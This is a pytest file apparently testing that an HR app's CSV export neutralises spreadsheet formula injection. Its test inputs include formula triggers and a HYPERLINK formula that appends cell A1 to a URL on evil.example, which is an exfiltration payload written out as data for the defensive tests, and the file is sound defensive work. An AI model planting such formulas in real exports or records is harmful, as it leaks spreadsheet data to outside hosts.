"""Spreadsheet formula injection in CSV exports."""

import csv
import io

import pytest

from app.extensions import db
from app.utils.csv_safety import csv_safe
from tests.helpers import add_employee, bearer, tenant


@pytest.mark.parametrize("value", [
    "=1+1", "+SUM(A1)", "-2+3", "@user", "＝1+1", '=HYPERLINK("http://evil.example")',
])
def test_formula_triggers_are_neutralised(value):
    assert csv_safe(value) == "'" + value


@pytest.mark.parametrize("value", [
    "  =cmd", "\t=x", "\r@SUM(A1)", "\n+1", "\x00=x", " =x", "﻿=x",
])
def test_triggers_hidden_behind_whitespace_or_control_characters_are_caught(value):
    assert csv_safe(value) == "'" + value


@pytest.mark.parametrize("value", [-1500, 0, 12.5, "-1500", "1,250.50", "-1,250.50", "+42"])
def test_numbers_and_numeric_text_stay_numeric(value):
    assert csv_safe(value) == value


@pytest.mark.parametrize("value", ["Amina Wanjiru", "Human Resources", "2026-11-25", "", None])
def test_ordinary_values_are_unchanged(value):
    assert csv_safe(value) == value


def test_headcount_export_neutralises_a_formula_in_an_employee_field(client):
    test_client, access, _ = client
    with test_client.application.app_context():
        # Stored directly: name validation would refuse this through the API,
        # but older records or other fields may still hold such text.
        add_employee(tenant(), "CSV-1", position_title='=HYPERLINK("http://evil.example/?"&A1)')
        db.session.commit()
    response = test_client.get("/api/v1/reports/headcount?format=csv", headers=bearer(access))
    assert response.status_code == 200
    rows = list(csv.reader(io.StringIO(response.get_data(as_text=True).lstrip("﻿"))))
    cells = [cell for row in rows[1:] for cell in row]
    assert "'=HYPERLINK(\"http://evil.example/?\"&A1)" in cells
    assert not any(cell.startswith("=") for cell in cells)
